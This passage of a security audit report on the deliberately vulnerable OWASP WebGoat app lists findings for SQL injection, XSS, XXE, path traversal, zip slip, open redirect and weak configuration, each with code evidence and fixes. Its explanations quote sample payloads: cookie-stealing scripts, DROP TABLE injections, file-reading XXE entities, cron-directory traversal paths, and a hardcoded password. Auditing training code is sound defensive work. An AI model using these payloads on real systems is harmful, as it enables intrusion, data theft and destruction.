- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: Both `listUsers()` and `usersService()` return all users in the system without verifying the caller is an admin (contrast with `usersFixed`, which does check `currentUser.isAdmin()`). Any authenticated (or possibly anonymous, depending on global config) user can enumerate all accounts and their password hashes/salts, enabling offline cracking and further attacks.

### [HIGH] Missing authorization on user creation allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(path = {"access-control/users", "access-control/users-admin-fix"}, ...)
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: `addUser` accepts an arbitrary `User` object from the request body and persists it with no authentication or authorization check, and no server-side restriction on role fields. An attacker can POST a JSON user with `admin: true` (mass assignment) to the `users-admin-fix` endpoint — which is supposed to be admin-only — and create an administrator account, gaining full admin privileges.

### [MEDIUM] Exposure of password hashes and salts in API responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43,57,70`
- **CWE**: CWE-200
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
.map(user -> new DisplayUser(user, PASSWORD_SALT_ADMIN))
```
- **Explanation**: `DisplayUser` is constructed with the password salt (and per the class's purpose, the hashed password) and serialized directly to clients in both the HTML view and JSON endpoints. Combined with the missing access control above, any user can harvest every account's password hash and salt and attempt offline brute-force attacks.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation, so an attacker can craft a link like `/OpenRedirect/realRedirect?url=https://evil.example.com` that sends victims to an attacker-controlled site via a trusted 302 redirect. This enables phishing, credential harvesting, and abuse of the application's domain reputation (and can bypass URL-based security filters that trust the origin domain).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via `fullName` parameter in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-43`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The user-controlled `fullName` parameter is passed unsanitized to `execute()`, which (per `ProfileUploadBase`) uses it to build the destination file path for the uploaded file. An attacker can supply a value like `../../../../../etc/passwd`-style relative paths (e.g., `fullName=../../webgoat/evil`) to write the uploaded file outside the intended per-user profile directory, achieving arbitrary file write on the server. This can lead to remote code execution (e.g., overwriting configuration or writing into web-served directories) or overwriting arbitrary files. The `fullName` value must be normalized and validated (strip path separators, reject `..`) before being used in path construction.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in File Upload via `fullName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is user-controlled and is used directly as the target filename without any sanitization or canonical-path validation before writing. An attacker can supply a value like `../../../../../etc/webgoat_pwned` (or on Windows `..\..\secret.jsp` placed in a web-served directory) to write arbitrary file content outside the intended upload directory. The `attemptWasMade()` check only happens *after* the file has already been written, so the traversal write succeeds regardless of whether the lesson's success condition is met. Impact: arbitrary file write on the server, which can lead to remote code execution (e.g., overwriting configuration files, cron jobs, or webapp resources).

### [LOW] Unfiltered File Read of First Directory Entry
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-22
- **Evidence**:
```java
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
.findFirst()
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters on extension but then opens `profileDirectoryFiles[0]` — the first entry in the directory regardless of the filter result. If a non-image file (e.g., an uploaded `.jsp`, `.properties`, or other sensitive file placed in the user's directory via the traversal above) happens to be first, its contents are returned to the client as base64, leaking arbitrary local file contents.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization (blacklist bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only mitigation is a single, non-recursive `String.replace("../", "")`. An attacker can bypass it with `....//` (which collapses back to `../` after one replacement), `..%2f..%2f` if decoded downstream, or Windows-style `..\` separators. This allows writing the uploaded file to arbitrary locations relative to the user's directory (e.g. overwriting files or planting files outside the intended upload folder), resulting in arbitrary file write / path traversal. A robust fix would canonicalize the path (`Path.normalize()`) and verify it stays within the intended base directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in image retrieval via URL-encoded `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker sends `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg` (or any encoded `../` sequence); the query string contains no literal `..` or `/`, so the filter passes, while the decoded `id` resolves to `../../path-traversal-secret.jpg` relative to the cats directory. `new File(dir, id + ".jpg")` then reads an arbitrary file outside the intended directory and returns its contents to the attacker (the secret-file branch even returns the raw bytes). This enables arbitrary file read on the server (e.g., `..%2f..%2f..%2fetc%2fpasswd` fails only because of the `.jpg` suffix appended — but the secret file and any attacker-known `.jpg`-suffixed or exact-name targets like the lesson secret are readable; the secret file itself is the intended exploit path and confirms full traversal). Impact: disclosure of sensitive files, including the assignment secret.

### [LOW] Directory listing disclosure on missing file
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the response body enumerates all files in the resolved parent directory. Combined with the traversal above, an attacker can list arbitrary directories' contents, aiding further exploitation.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name is used directly to build the destination path without canonicalization or a containment check. An attacker uploads a zip containing an entry named `../../../../etc/cron.d/evil` (or `..\..\..\...` on Windows). `new File(dir, name)` resolves the `..` segments, so `Files.copy` writes attacker-controlled content to arbitrary locations on the server filesystem (e.g., overwriting `~/.ssh/authorized_keys`, webapp config, or cron jobs), leading to remote code execution or account takeover. The fix is to verify `f.getCanonicalPath().startsWith(tmpZipDirectory.toFile().getCanonicalPath() + File.separator)` before extraction.

### [MEDIUM] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and may contain path segments (e.g., `../../evil.zip`). `Path.resolve` with an absolute path even fully replaces the temp directory, so the uploaded file can be written outside the temp directory, overwriting arbitrary files writable by the application user. Only the `.zip` extension is checked (line 58), which the attacker can trivially include.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable authentication cookie (no integrity protection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking)
- **Evidence**:
```
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
```
- **Explanation**: The `spoof_auth` cookie is the sole authentication credential, but it is merely encoded (via `EncDec.encode/decode`) rather than cryptographically signed or encrypted with a server-held key. An attacker who knows or reverse-engineers the encoding scheme can craft a cookie for any user — including the privileged `tom` account — and be fully authenticated without knowing the password. The `credentialsLoginFlow` even leaks the exact encoded cookie value for the logged-in user in the response output (line 80), making the encoding trivially recoverable. The cookie should instead be a server-side session ID or an HMAC-signed, tamper-proof token.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie value protected by reversible, keyless obfuscation instead of a cryptographic MAC
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is just lowercase + append salt + reverse + hex + Base64 — all fully reversible transformations with no secret key. The `SALT` is a random string generated once per JVM, but it is embedded in every produced token, so an attacker who obtains a single valid cookie can recover it by decoding (Base64 → hex → reverse → strip suffix). They can then forge a cookie for any value (e.g., impersonate another user) and re-encode it so it passes validation. This is an integrity bypass of the spoof-cookie lesson's token mechanism; a keyed HMAC (e.g., HMAC-SHA256 with a server-side secret) should be used instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can submit e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` to dump credentials from other tables, or use boolean/error-based injection to extract arbitrary data. The `unionQueryChecker` only *detects* UNION usage for scoring and does not sanitize or block anything, so no mitigation exists. Impact: full disclosure of the (in-memory) database contents reachable by the application's DB user. Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the flaw is real and exploitable by any authenticated user of the instance. Remediation in production code would be a `PreparedStatement` with a bound parameter.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied `action_string` request parameter is concatenated directly into the SQL statement and executed with a plain `Statement`. An attacker can inject arbitrary SQL (e.g., `%' OR 1=1 --` to dump all rows, or `%'; DROP TABLE access_log; --` to destroy the table, which the lesson logic even treats as "success"). This allows data exfiltration, tampering, and denial of service against the database. The fix is to use a `PreparedStatement` with a bound parameter.

### [MEDIUM] Reflected exception message in response (potential XSS / info leak)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82`
- **CWE**: CWE-79
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw `SQLException` message (and at line 91, any `Exception` message) is concatenated into the HTML response without escaping. Since the exception text can be influenced by attacker-controlled input (e.g., via injected SQL syntax errors), an attacker can inject markup/script into the rendered page (stored/reflected XSS depending on how the client renders `output`), and the messages also leak internal database details (table names, H2 error text) aiding further exploitation. Use output encoding and generic error messages.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL query string, while only `login_count` is bound as a parameter. An attacker can supply `userid=1 OR 1=1` (or `userid=1 UNION SELECT ...`) to bypass the WHERE clause, dump arbitrary rows from `user_data`, or via UNION/stacked techniques extract or modify data in the database. The returned rows and error messages are echoed back to the attacker, making exploitation and data exfiltration straightforward. The parameter must be bound with `query.setString(2, accountName)` instead of concatenation.

### [MEDIUM] Reflected XSS via unescaped user input in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` (and the query string containing the attacker-controlled `userid`) are embedded into the response output without HTML encoding. An attacker can craft a link with `login_count=<script>alert(document.cookie)</script>` or inject HTML through `userid` (e.g., `userid=<img src=x onerror=...>`), which is reflected back in the failed/success output and executed in the victim's browser, enabling session theft or defacement. All user-supplied values echoed into output should be HTML-escaped.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` come directly from the HTTP request (`@RequestParam`) and are concatenated into the SQL query executed with `Statement.executeQuery()`. An attacker can break out of the string literal (e.g. `name=' OR '1'='1' --`) to bypass authentication of the `auth_tan` condition and dump all employee rows, or use UNION/error-based injection to extract arbitrary data from the database. Even though this is a training lesson, the endpoint is a live, unauthenticated-to-lesson-data injection sink; a parameterized `PreparedStatement` is required.

### [HIGH] Second-order SQL injection in audit log function
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-142`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  ...
  statement.executeUpdate(logQuery);
```
- **Explanation**: The attacker-controlled query string is passed to `log()`. The naive `replace('\'', '"')` "sanitization" is insufficient: a payload such as `name = x'"` or values containing `"` followed by SQL metacharacters can still break out of the `'"..."'` literal in the INSERT (e.g. input ending with `"'` becomes `"'"` inside a single-quoted literal, closing it). This allows injection into the `access_log` table via `executeUpdate`, enabling stacked/modified statements depending on the DB (e.g. `; DROP TABLE ...` on H2/MySQL with multi-statement enabled). Use a `PreparedStatement` with bound parameters.

### [MEDIUM] Reflected XSS via unescaped database output and error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118` (also lines 89, 95)
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Result-set values and SQL exception messages are concatenated into HTML and returned in the response without encoding. An attacker who can inject stored data (e.g. via the SQL injection above inserting `<script>` payloads into employees or access_log) achieves stored XSS; `e.getMessage()` also reflects attacker-controlled SQL fragments back into the page. Use output encoding / templating with auto-escaping.

### [LOW] Verbose SQL error messages returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:87-97`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
```
- **Explanation**: Raw database exception messages (including SQL syntax details, table/column names, and driver info) are returned to the user, facilitating error-based SQL injection enumeration. Log server-side and return a generic message instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed with `statement.execute()`. An attacker can inject arbitrary SQL (e.g., `name = ' OR '1'='1' --` or stacked/modified statements depending on driver configuration) to read or modify the `employees` table, bypass authentication checks, or escalate salaries. The lesson intentionally demonstrates this, but in a real application this is a textbook exploitable SQL injection. Parameterized `PreparedStatement` should be used instead.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of untrusted XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw, attacker-controlled `payload` request parameter is deserialized directly by XStream with no security framework configured (no `XStream.addPermission`/`denyTypes` hardening). XStream's default policy allows instantiating arbitrary classes from the XML, enabling classic gadget-chain attacks such as CVE-2013-7285 (e.g., `dynamic-proxy`/`EventHandler` payloads) leading to remote code execution on the server. The string sanitization at lines 34–40 only strips whitespace characters and does not block any malicious class or gadget elements, so it provides no protection. An attacker can POST a crafted XML payload to `/VulnerableComponents/attack1` and achieve arbitrary command execution.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized `field1` echoed into HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string that is returned in the response body (`output(cart.toString())`) without any output encoding or sanitization. An attacker can craft a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<script>alert(document.cookie)</script>&field2=x` and induce a victim to open it; the injected script executes in the victim's browser session context, enabling cookie/session theft or actions on the victim's behalf. The `XSS_PATTERN` check only detects the literal `<script>alert(...)</script>` form and is trivially bypassed (e.g., `<img src=x onerror=alert(1)>`, `<svg onload=...>`, or event-handler payloads), so it provides no real defense. (Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the reflected-XSS sink is real and exploitable as shown.)

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint takes the raw request body (`@RequestBody String commentStr`) and passes it to `comments.parseXml(commentStr, false)`. The `false` argument disables XXE protection (in `CommentsCache` the parser is configured with external entity/DOCTYPE resolution enabled), so an attacker can submit XML containing an external entity reference. Because this is the *blind* variant, the parsed content is not returned in the response; instead the attacker exfiltrates data out-of-band, e.g. via an entity loading `file:///.../XXE/<user>/secret.txt` referenced from a DTD fetched from an attacker-controlled server (WebWolf), leaking arbitrary local files. Impact: disclosure of local files (including the per-user secret file created at line 61) and potential SSRF via external entity resolution.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when `securityEnabled` is false
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser hardening (disabling external DTD/schema access) is applied only when the `securityEnabled` flag is true. When callers pass `false`, the `XMLInputFactory` is left with default settings, so attacker-controlled `xml` can contain a DOCTYPE with external entities (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) that get resolved during unmarshalling. This allows local file disclosure, internal network requests (SSRF via `http://` entities), and denial of service (billion laughs). Even in the "secure" path, only external DTD/schema access is restricted — depending on the JDK, internal entity expansion is not limited here, so entity-expansion DoS may still apply. The protections should be applied unconditionally, and `SUPPORT_DTD` set to false.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled XML body and parses it with external entity processing enabled (the `false` flag disables secure processing). An attacker can submit a payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>` to read local files or perform SSRF against internal services. The parsed entity content is stored in the comment and echoed back, and the exception stack trace is also returned to the client (line 67), making exfiltration trivial. Impact: arbitrary local file read, SSRF, potential RCE via file upload/PHP wrappers depending on parser configuration.

### [LOW] Verbose exception stack trace returned in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Full internal exception stack traces (including class names, file paths, and library versions) are returned to the client, aiding attackers in fingerprinting the application and refining further attacks such as the XXE above.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts raw, attacker-controlled XML (`@RequestBody String commentStr`) and parses it with external entity processing enabled (the `false` flag passed to `parseXml` disables secure/disallow-DOCTYPE configuration). An attacker can submit a comment containing a DOCTYPE with external entities (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files from the server, perform SSRF against internal services, or cause denial of service via entity expansion ("billion laughs"). The parsed entity content is then stored in the comment (`comments.addComment`) and reflected back, enabling out-of-band and in-band data exfiltration. The bundled sample DTD at lines 83–88 confirms the intended exfiltration channel (`http://.../landing?text=%file;`).

### [LOW] Verbose exception stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Full stack traces of unhandled exceptions are returned in the HTTP response, disclosing internal class names, file paths, and library versions that help attackers fingerprint the application and craft targeted attacks (e.g., identifying exploitable dependency versions).

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled and is resolved against the user's upload directory without any normalization or filename sanitization. A filename such as `../../../../etc/cron.d/evil` (or `..\\..\\webapps\\app\\shell.jsp` on Windows) escapes the per-user directory, allowing an authenticated user to **write arbitrary files anywhere the application process can write** and to **delete arbitrary files** via `Files.deleteIfExists` (line 92). This can lead to remote code execution (e.g., overwriting config/scripts/JSPs) or denial of service by deleting critical files. The filename should be sanitized with `Paths.get(filename).getFileName()` and validated to remain within the destination directory.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext. Any database read access (SQL injection, backup leak, log dump) directly exposes all user credentials, which are often reused. Use BCrypt/Argon2 instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, an attacker can craft a cross-site page that performs authenticated state-changing requests (e.g., POST `/files`, `/requests`, password changes) on behalf of a logged-in victim using session cookies.

### [MEDIUM] Unauthenticated file upload endpoint
- **File`: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can POST files to `/files` without authentication. Combined with the unauthenticated GET on `/files/**` (line 41), this turns WebWolf into an open file hosting service, enabling storage of malicious content (phishing payloads, malware) and potential denial of service via disk exhaustion.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator endpoints expose environment and configuration (potential secret disclosure)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web with `show-details=always`. These endpoints reveal configuration properties, including the keystore password, OAuth client secret, and database connection details (values from lines 13–14, 84–85 are resolvable via `env`). Any user who can reach the application (bound to 0.0.0.0 in Docker per line 46 comment) can retrieve these secrets and configuration, enabling further attacks such as keystore compromise or OAuth client impersonation.

### [LOW] Stack traces disclosed to clients on errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Stack traces are always included in error responses, leaking internal class names, library versions, file paths, and potentially sensitive values to attackers, aiding exploitation of other vulnerabilities.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If the environment variable is not set, the TLS keystore is protected by the trivially guessable password `password`, and the keystore itself ships on the classpath (line 13). An attacker with access to the deployed artifact can extract the private key.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side source
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded in JavaScript shipped to the browser. Anyone can view the page source and extract the credential, then authenticate as the user directly, bypassing the intended lesson flow.

### [MEDIUM] Tokens stored in localStorage (XSS-stealable)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
